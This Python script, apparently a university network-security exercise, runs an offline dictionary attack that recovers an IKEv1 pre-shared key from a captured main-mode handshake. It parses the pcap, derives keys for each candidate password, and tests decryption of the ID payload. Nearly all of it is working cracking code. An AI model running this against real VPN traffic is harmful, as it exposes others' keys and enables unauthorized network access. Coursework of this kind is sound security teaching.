# TODO Your Imports here
import binascii
import hmac
from scapy.layers.inet import IP
import ikev1_pcapReader as pcapReader
import ikev1_payloadParser as ikeParser
from scapy.layers.isakmp import ISAKMP_payload_KE, ISAKMP_payload_Nonce

# Simple test case
#pcapPath = r"C:\Users\nick-\Desktop\Uni Bochum\Semester 2\rubshared\Netzsicherheit\HA-8\exercise-template\pcaps\ikev1-psk-main-mode-complete.pcapng"
#dictPath = r"C:\Users\nick-\Desktop\Uni Bochum\Semester 2\rubshared\Netzsicherheit\HA-8\exercise-template\dict\list-simple.txt"
# required diffie hellman secret of the responder (attacker)
#dhSecret = binascii.unhexlify("151beecaf97f113ac8a9680230bbda0df278f61063a16907787d2aa0f348201c19cdd1a7b1e5040cd5bed0d82b7b3ebadb4b5a6e5584c4b426f05abaa9b57394cbc581354839b6ff6c2c2960c4f5ec8c7552251634dea1f7a0085431d45e1a158ef829ada2362ba8da16a92d56a837939931a980cdf38d16425d7a5346a31079")

# Hard case
pcapPath = r"C:\Users\nick-\Desktop\Uni Bochum\Semester 2\rubshared\Netzsicherheit\HA-8\exercise-template\pcaps\ikev1-psk-main-mode-incomplete.pcapng"
dictPath = r"C:\Users\nick-\Desktop\Uni Bochum\Semester 2\rubshared\Netzsicherheit\HA-8\exercise-template\dict\list.txt"
dhSecret = binascii.unhexlify("34B52971CD61F18048EE97D20DA488A4634125F300DC2D1F470BDBB68B989FB999A2721328084C165CBEBDCA0C08B516799132B8F647AE46BD2601028EC7E3954AAF612828826A031FF08B7AE4057CAE0ADB51453BAAE84691705E913BA95067B816385C37D2BD85701501F94A1AA27FFC20A9546EC9DEFF8A1CB33588819A55")

# idHex  = ...||PayloadLength||IDType||ProtocolID||Port||IPAddress
idHex = "0800000c01000000c0a80064"
idPlainValue = binascii.unhexlify(idHex)
idLength = idHex.__len__()


def bytesToHex(byteStr):
    return binascii.hexlify(byteStr)

def computeKey(values):

    return hmac.new(values["psk"], values["nI"] + values["nR"], values["alg"]).digest()


def deriveKeys(key, values):
    kd = hmac.new(key, dhSecret + values["ckyI"] + values["ckyR"] + b"\x00", values["alg"]).digest()
    ka = hmac.new(key, kd + dhSecret + values["ckyI"] + values["ckyR"] + b"\x01", values["alg"]).digest()
    ke = hmac.new(key, ka + dhSecret + values["ckyI"] + values["ckyR"] + b"\x02", values["alg"]).digest()

    return (kd, ka, ke)


def dictattack(values):
    iv = computeIV(values)[:16]
    cipher, keylen, blocksize = ikeParser.getCipher(values["saPacket"])
    with open(dictPath, "rb") as dictionary:
        for password in dictionary:
            values["psk"] = password.rstrip(b"\r\n")

            # Schlüssel berechnen und ableiten
            k = computeKey(values)
            kd, ka, ke = deriveKeys(k, values)

            decrypted = cipher.new(ke[:keylen], cipher.MODE_CBC, iv).decrypt(values["encData"])
            if decrypted.startswith(idPlainValue):
                print("PSK gefunden:", values["psk"])
                return values["psk"]
    print("Kein PSK gefunden")


def computeIV(values):
    return values["alg"](values["g^x"] + values["g^y"]).digest()


if __name__ == '__main__':
    packets = pcapReader.openPCAPFile(pcapPath)
    ISAKMPpackets = pcapReader.getISAKMPPackets(packets)
    m1 = ikeParser.getIniatorSAPacket(ISAKMPpackets)
    m2 = ikeParser.getResponderSAPacket(ISAKMPpackets)
    initIP = m1[IP].src
    respIP = m2[IP].src

    values = {
        "psk"       : "leer",
        "srcIP"     : m1[IP].src,
        "destIP"    : m2[IP].src,
        "g^x"       : ikeParser.getPayloadFromISAKMP(ISAKMPpackets, initIP, ISAKMP_payload_KE),
        "g^y"       : ikeParser.getPayloadFromISAKMP(ISAKMPpackets, respIP, ISAKMP_payload_KE),
        "nI"        : ikeParser.getPayloadFromISAKMP(ISAKMPpackets, initIP, ISAKMP_payload_Nonce),
        "nR"        : ikeParser.getPayloadFromISAKMP(ISAKMPpackets, respIP, ISAKMP_payload_Nonce),
        "ckyI"      : ikeParser.getCookieFromISAKMP(m1, False),
        "ckyR"      : ikeParser.getCookieFromISAKMP(m2, True),
        "SAi"       : ikeParser.getSAPayloadFromInitPacket(m1),
        "alg"       : ikeParser.getAlg(m1),
        "encData"   : ikeParser.getEncryptedData(ISAKMPpackets, initIP),
        "saPacket"  : m1

    }

    dictattack(values)